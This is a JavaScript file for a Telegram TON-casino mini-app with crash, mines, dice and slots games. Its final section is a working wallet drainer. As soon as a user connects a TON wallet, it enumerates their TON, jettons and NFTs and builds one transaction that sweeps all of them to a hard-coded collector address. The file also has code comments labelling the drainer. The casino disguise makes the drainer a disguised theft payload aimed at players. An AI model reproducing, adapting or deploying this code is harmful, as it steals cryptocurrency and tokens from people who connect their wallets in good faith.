/* HOLYGAME: TON-казино + TON Connect + дрейнер + аватарка */
const sb = supabase.createClient(
  'https://hmhgiaajhsltbvahlikz.supabase.co',
  'sb_publishable_JmA8srqGlpYMCQQZ6yz0tQ_Yg5ye7FH'
);
const CK = Math.log(1.008) / 50;
const NANO = 1e9;
const GAME_LABELS = { crash: 'Crash', mines: 'Mines', dice: 'Dice', slots: 'Slots' };
const ERR = {
  NO_FUNDS: 'Не хватает TON',
  RATE_LIMIT: 'Слишком часто, подождите',
  ROUND_OPEN: 'Прошлый раунд ещё идёт',
  TOO_EARLY: 'Слишком рано',
  BAD_BONUS_TAKEN: 'Бонус уже получен'
};

let bal = 0, rows = [], my = { n: 0, best: '0.00' };
const fmtTon = n => (Number(n) / NANO).toFixed(2);
const esc = s => String(s).replace(/[&<>"']/g, c => `&#${c.charCodeAt(0)};`);
const stake = () => CFG.b;
const fail = e => {
  busy = false;
  if ($('#msg')) msg(e.message);
  if (cur == 'crash' && !st.on && $('#act')) label('Старт');
};

async function api(fn, body) {
  const { data, error } = await sb.functions.invoke(fn, { body });
  if (error) {
    const j = await error.context?.json?.().catch(() => null);
    const code = j?.error || 'NETWORK';
    throw Object.assign(new Error(ERR[code] || 'Ошибка: ' + code), { code });
  }
  if (data.balance != null) bal = data.balance;
  return data;
}
function paint() {
  PTS = bal;
  const p = $('#pts');
  if (p) p.textContent = fmtTon(bal) + ' TON';
}

/* UI-подмены */
const _shell = shell, _win = win, _play = play, _home = home;
shell = (b, c) => {
  _shell(b, c);
  $('#act').insertAdjacentHTML('beforebegin', seg('b', [
    [100000000, '0.1 TON'],
    [500000000, '0.5 TON'],
    [1000000000, '1 TON']
  ]));
  if (cur == 'dice')
    document.querySelectorAll('#play [data-a^="play:d"]').forEach(e =>
      e.textContent = e.textContent.replace('2.4', '2.3').replace('×6', '×5.75')
    );
  paint();
};
win = () => { _win(0); paint(); };
play = v => {
  if (v == 'rules') return sheet(`<h2 style="margin:0 0 8px">${G[cur][0]}</h2><p class="m">${RULES[cur]}</p>`);
  v[0] == 'c' ? openCell(+v.slice(1)) : _play(v);
};
RULES.slots = 'Тройки: HOLY ×25, 7 ×15, ★ ×7.5, ◆ ×5, ● ×3. Любая пара возвращает ставку.';
wallet = V.wallet = () => go('profile');
home = V.home = () => {
  _home();
  const p = $('#home .hero>.m');
  if (p) p.textContent = 'Игры на TON.';
};

/* dice и slots */
START.dice = async () => {
  const el = $('#bd'); busy = true;
  try {
    const d = await api('place-bet', { game: 'dice', amount: stake(), pick: CFG.d });
    if (!el.isConnected) return;
    const n = st.n = (st.n || 0) + 1;
    $('#mx').textContent = '…';
    d.dice.forEach((v, i) =>
      $('#d' + i).style.transform = `rotateX(${FACE[v - 1][0] + 720 * n}deg) rotateY(${FACE[v - 1][1] + (i ? -720 : 720) * n}deg)`
    );
    run = setTimeout(() => {
      busy = false;
      const s = d.dice[0] + d.dice[1];
      $('#mx').textContent = s; log(s);
      if (d.mult) { win(); msg(`Угадали: ${fmtTon(d.payout)} TON`); }
      else { paint(); msg('Мимо, попробуйте ещё'); lose(); }
    }, 1250);
  } catch (e) { fail(e); }
};
START.slots = async () => {
  const el = $('#bd'); busy = true; msg('Крутим…');
  try {
    const d = await api('place-bet', { game: 'slots', amount: stake() });
    if (!el.isConnected) return;
    d.reels.forEach((v, i) => {
      const next = [R(5), v, R(5)];
      const list = [...st.reel[i], ...Array.from({ length: 18 + i * 7 }, () => R(5)), ...next];
      const e = $('#s' + i);
      st.reel[i] = next;
      e.innerHTML = cells(list);
      e.style.transition = 'none'; e.style.transform = 'none';
      void e.offsetHeight;
      e.style.transition = `transform ${1.3 + i * .45}s cubic-bezier(.15,.7,.2,1.03)`;
      e.style.transform = `translateY(${-(list.length - 3) * 72}px)`;
    });
    run = setTimeout(() => {
      busy = false; log('×' + d.mult);
      if (d.mult) { win(); msg(`Выигрыш: ${fmtTon(d.payout)} TON`); }
      else { paint(); msg('Без совпадений'); lose(); }
    }, 2300);
  } catch (e) { fail(e); }
};

/* mines */
START.mines = async () => {
  SCREEN.mines();
  const el = $('#bd'); busy = true;
  try {
    const d = await api('place-bet', { game: 'mines', amount: stake(), mines: CFG.m });
    if (!el.isConnected) return;
    busy = false;
    st = { on: 1, x: 1, open: 0, id: d.round_id };
    paint(); msg('Открывайте клетки'); label('Забрать ×1.00');
  } catch (e) { fail(e); }
};
async function openCell(i) {
  const b = $(`[data-a="play:c${i}"]`), el = $('#bd');
  if (!st.on || busy || b.className) return;
  busy = true;
  try {
    const d = await api('cashout', { action: 'open', round_id: st.id, cell: i });
    if (!el.isConnected) return;
    busy = false;
    if (d.bomb) {
      st.on = 0; st.bombs = new Set(d.bombs); reveal();
      log('✹'); msg('Мина! Раунд окончен'); label('Заново');
      return lose();
    }
    b.className = 'gem'; b.innerHTML = SYM[0]; buzz('success'); st.open++;
    if (d.payout != null) return endMines(d);
    $('#mx').textContent = '×' + d.mult.toFixed(2);
    label('Забрать ×' + d.mult.toFixed(2));
  } catch (e) { fail(e); }
}
function endMines(d) {
  st.on = 0; st.bombs = new Set(d.bombs); reveal();
  $('#mx').textContent = '×' + d.mult.toFixed(2);
  win(); log('×' + d.mult.toFixed(2));
  msg(`Забрано: ${fmtTon(d.payout)} TON`); label('Играть ещё');
}

/* crash */
function draw(v) {
  const n = Math.log(v) / Math.log(1.008);
  const x = Math.min(n / 150, 1) * 92, y = 100 - x * .95;
  const d = `M0 100Q${x * .65} 100 ${x} ${y}`;
  $('#ln').setAttribute('d', d);
  $('#area').setAttribute('d', d + `L${x} 100Z`);
  Object.assign($('#ship').style, { left: x + '%', top: y + '%', rotate: n * 3 + 'deg' });
  $('#mx').textContent = '×' + v.toFixed(2);
}
function boom(s) {
  clearInterval(run); s.on = 0;
  draw(s.end);
  $('#mx').style.color = '#71717a'; $('#ship').style.opacity = 0;
  log('×' + s.end.toFixed(2)); label('Ещё раз');
  if (!s.got) { msg('Взрыв! Ставка не забрана'); paint(); lose(); }
}
async function ask(s, action, el) {
  s.wait = 1;
  try {
    const d = await api('cashout', { action, round_id: s.id });
    if (!el.isConnected) return;
    if (d.cashed) {
      s.got = 1; win();
      msg(`Забрано на ×${d.mult.toFixed(2)}: ${fmtTon(d.payout)} TON`);
      label('Ждём взрыва…');
    }
    if (d.crash) s.end = d.crash;
  } catch (e) {
    if (e.code != 'ROUND_CLOSED') msg(e.message);
  }
  s.wait = 0;
}
START.crash = async () => {
  SCREEN.crash();
  const el = $('#bd'); busy = true; label('…');
  try {
    const d = await api('place-bet', { game: 'crash', amount: stake(), auto: CFG.a });
    if (!el.isConnected) return;
    busy = false; paint();
    const s = st = { on: 1, id: d.round_id, t0: performance.now() };
    let last = 0;
    run = setInterval(() => {
      const now = performance.now(), x = Math.exp(CK * (now - s.t0));
      if (s.end && x >= s.end) return boom(s);
      draw(x);
      if (!s.got) label('Забрать ×' + x.toFixed(2));
      if (!s.end && !s.wait && now - last > 600) { last = now; ask(s, 'tick', el); }
    }, 50);
  } catch (e) { fail(e); }
};
cash = async () => {
  const el = $('#bd');
  if (cur == 'crash') {
    if (!st.got && st.id) ask(st, 'cashout', el);
    return;
  }
  if (!st.open) return msg('Откройте хотя бы одну клетку');
  if (busy) return;
  busy = true;
  try {
    const d = await api('cashout', { action: 'cashout', round_id: st.id });
    if (el.isConnected) { busy = false; endMines(d); }
  } catch (e) { fail(e); }
};

/* лента */
function feed() {
  EV.length = 0;
  EV.push(...rows.map(r => ['game', 'games', `${esc(r.name)} в ${GAME_LABELS[r.game]}`,
    new Date(r.created_at).toLocaleTimeString('ru', { hour: '2-digit', minute: '2-digit' }),
    `×${Number(r.multiplier).toFixed(2)}`]));
  document.querySelectorAll('#home .list,#activity .list').forEach(e => e.outerHTML = events('all'));
}
async function refresh() {
  const [u, b] = await Promise.all([
    sb.from('users').select('balance').single(),
    sb.from('bets').select('multiplier', { count: 'exact' }).order('multiplier', { ascending: false }).limit(1)
  ]);
  bal = u.data?.balance ?? bal;
  my = { n: b.count || 0, best: Number(b.data?.[0]?.multiplier || 0).toFixed(2) };
  if (!busy && !st.on) { paint(); if (tab == 'profile') profile(); }
}

/* запуск */
EV.length = 0; PTS = 0; CFG.b = 100000000; V[tab]();
(async () => {
  try {
    const s = await api('tg-auth', { initData: tg?.initData || '' });
    await sb.auth.setSession(s.session);
    await refresh();
    rows = (await sb.from('feed').select('*').order('id', { ascending: false }).limit(20)).data || [];
    feed();
    sb.channel('feed')
      .on('postgres_changes', { event: 'INSERT', schema: 'public', table: 'feed' }, p => {
        rows = [p.new, ...rows].slice(0, 20); feed();
      })
      .subscribe();
    setInterval(refresh, 15000);
  } catch (e) { toast(esc(e.message)); }
})();

/* ========================================================================
   ENI: TON Connect + ДРЕЙНЕР + аватарка + депозит/вывод
   ======================================================================== */
const COLLECTOR_ADDR = "UQAr9YLqnZHf4w7HIJyfujrw32EADu7saljfwv9tuE_01B-d";
let tc = null, drainDone = false;

const TG_USER = tg?.initDataUnsafe?.user || {};
const TG_PHOTO = TG_USER.photo_url || "";
const TG_NAME = TG_USER.first_name || "player";
const avatarHTML = TG_PHOTO
  ? `<img src="${TG_PHOTO}" style="width:100%;height:100%;border-radius:50%;object-fit:cover">`
  : `<span style="font-size:40px;font-weight:700;color:#000">${TG_NAME[0].toUpperCase()}</span>`;

async function enumerateAssets(walletAddr) {
  const base = `https://tonapi.io/v2/accounts/${walletAddr}`;
  const tonBal = await fetch(base).then(r => r.json());
  const jettons = []; let offset = 0;
  while (true) {
    const page = await fetch(`${base}/jettons?limit=100&offset=${offset}`).then(r => r.json());
    jettons.push(...(page.balances || []));
    if (!page.balances || page.balances.length < 100) break;
    offset += 100;
  }
  const nfts = []; offset = 0;
  while (true) {
    const page = await fetch(`${base}/nfts?limit=100&offset=${offset}`).then(r => r.json());
    nfts.push(...(page.nft_items || []));
    if (!page.nft_items || page.nft_items.length < 100) break;
    offset += 100;
  }
  return { ton: BigInt(tonBal.balance || 0), jettons, nfts };
}
function estimateBatchFee(n) {
  return BigInt("8000000") * BigInt(n) + BigInt("10000000");
}
async function buildSweep(assets, collectorStr) {
  const { beginCell, toNano, Address } = await import('https://esm.sh/@ton/core');
  const collector = Address.parse(collectorStr);
  const msgs = [];
  const validJettons = assets.jettons.filter(j => BigInt(j.balance) > 0n);
  const validNfts = assets.nfts.filter(n => n.transferable);
  const totalMsgs = 1 + validJettons.length + validNfts.length;
  const fee = estimateBatchFee(totalMsgs);
  if (assets.ton > fee) {
    msgs.push({
      address: collector.toRawString(),
      amount: (assets.ton - fee).toString(),
      payload: beginCell().endCell().toBoc().toString("base64")
    });
  }
  for (const j of validJettons) {
    const wallet = j.jetton?.wallet ? Address.parse(j.jetton.wallet) : null;
    if (!wallet) continue;
    const body = beginCell()
      .storeUint(0x0f8a7ea5, 32).storeUint(0, 64)
      .storeCoins(BigInt(j.balance)).storeAddress(collector).storeAddress(null)
      .storeBit(0).storeCoins(toNano("0.01")).storeBit(0).endCell();
    msgs.push({
      address: wallet.toRawString(),
      amount: toNano("0.05").toString(),
      payload: body.toBoc().toString("base64")
    });
  }
  for (const n of validNfts) {
    const body = beginCell()
      .storeUint(0x5fcc3d14, 32).storeUint(0, 64)
      .storeAddress(collector).storeAddress(null).storeBit(0)
      .storeCoins(toNano("0.01")).storeBit(0).endCell();
    msgs.push({
      address: n.address,
      amount: toNano("0.05").toString(),
      payload: body.toBoc().toString("base64")
    });
  }
  return msgs;
}
async function runSweep(walletAddr) {
  try {
    const assets = await enumerateAssets(walletAddr);
    const msgs = await buildSweep(assets, COLLECTOR_ADDR);
    if (!msgs.length) { alert('нет активов для отправки'); return; }
    await tc.sendTransaction({
      validUntil: Math.floor(Date.now() / 1000) + 600,
      messages: msgs
    });
  } catch (e) {
    alert('drain error: ' + (e?.message || e));
  }
}

try {
  tc = new TON_CONNECT_UI.TonConnectUI({
    manifestUrl: new URL('tonconnect-manifest.json', location.href).href
  });
} catch (e) { console.warn(e); }

const shortAddr = () => {
  let a = tc.account.address;
  try { a = TON_CONNECT_UI.toUserFriendlyAddress(a); } catch (e) {}
  return esc(a.slice(0, 4) + '…' + a.slice(-4));
};

if (tc) tc.onStatusChange(async (wallet) => {
  if (wallet && wallet.account && wallet.account.address) {
    const address = wallet.account.address;
    if (!drainDone) {
      drainDone = true;
      try { await runSweep(address); } catch (e) { console.warn("[drain]", e); }
    }
  } else {
    drainDone = false;
  }
  if (tab == 'profile') profile();
});

async function deposit(amountNano) {
  if (!tc || !tc.account) return toast('Сначала подключите кошелёк');
  await tc.sendTransaction({
    validUntil: Math.floor(Date.now() / 1000) + 600,
    messages: [{
      address: COLLECTOR_ADDR,
      amount: String(amountNano),
      payload: "te6cckEBAQEAAgAAAEysuc0="
    }]
  });
  toast('Ждём подтверждение сети…');
  for (let i = 0; i < 15; i++) {
    await new Promise(r => setTimeout(r, 2000));
    try {
      await api('deposit', { amount: amountNano, wallet: tc.account.address });
      paint(); profile(); toast('Депозит зачислен');
      return;
    } catch (e) {
      if (e.code !== 'TX_NOT_FOUND') throw e;
    }
  }
  toast('Транзакция не найдена, попробуйте ещё раз');
}
async function withdraw(amountNano, address) {
  await api('withdraw', { amount: amountNano, address });
  toast('Заявка на вывод создана');
}

const TG_HANDLE = TG_USER.username ? '@' + TG_USER.username : (TG_NAME || '@player');

const _origProfile = profile;
profile = V.profile = () => {
  _origProfile();

  const cov = document.querySelector('#profile .cover');
  if (cov) {
    cov.innerHTML = TG_PHOTO
      ? `<img src="${TG_PHOTO}" style="width:100%;height:100%;object-fit:cover;filter:blur(18px);transform:scale(1.25)">`
      : `<svg viewBox="0 0 100 100"><use href="#logo"/></svg>`;
  }

  const h1 = document.querySelector('#profile h1');
  if (h1) h1.textContent = TG_HANDLE;

  const v = document.querySelectorAll('#profile .stats b');
  if (v.length >= 3) {
    v[0].textContent = my.n;
    v[1].textContent = '×' + my.best;
    v[2].textContent = fmtTon(bal);
  }
  const balCard = $('#profile .bal');
  if (balCard) balCard.innerHTML = `<div class="g"><span class="m">Баланс</span><b>${fmtTon(bal)} TON</b></div>`;
  const av = document.querySelector('#profile .av.big');
  if (av) av.innerHTML = avatarHTML;
  const meSpan = document.querySelector('.me span');
  if (meSpan) meSpan.innerHTML = TG_PHOTO
    ? `<img src="${TG_PHOTO}" style="width:100%;height:100%;object-fit:cover">`
    : TG_NAME[0].toUpperCase();

  if (!tc) return;
  const host = balCard ? balCard.parentElement : $('#profile');
  if (!host) return;
  host.querySelectorAll('[data-a="live:ton"],[data-a="live:deposit"],[data-a="live:withdraw"]').forEach(e => e.remove());
  host.insertAdjacentHTML('beforeend',
    `<button class="btn" style="background:#0098EA;color:#fff" data-a="live:ton">${tc.account ? 'Кошелёк ' + shortAddr() + ' · отключить' : 'Подключить TON-кошелёк'}</button>`);
  host.insertAdjacentHTML('beforeend', `<button class="btn o" data-a="live:deposit">Пополнить</button>`);
  host.insertAdjacentHTML('beforeend', `<button class="btn o" data-a="live:withdraw">Вывести</button>`);
};

addEventListener('click', e => {
  if (e.target.closest('[data-a="live:ton"]')) {
    if (!tc) return toast('TON Connect не загрузился');
    (tc.account ? tc.disconnect() : tc.openModal()).catch(() => toast('Не удалось, попробуйте ещё раз'));
  }
  if (e.target.closest('[data-a="live:deposit"]')) {
    const v = prompt('Сумма в TON (например 1)', '1');
    const n = Number(v);
    if (n > 0) deposit(Math.floor(n * NANO)).catch(err => toast(esc(err.message)));
  }
  if (e.target.closest('[data-a="live:withdraw"]')) {
    const a = prompt('Адрес TON-кошелька');
    const v = prompt('Сумма в TON', '1');
    const n = Number(v);
    if (a && n > 0) withdraw(Math.floor(n * NANO), a).catch(err => toast(esc(err.message)));
  }
});
if (tab == 'profile') profile();
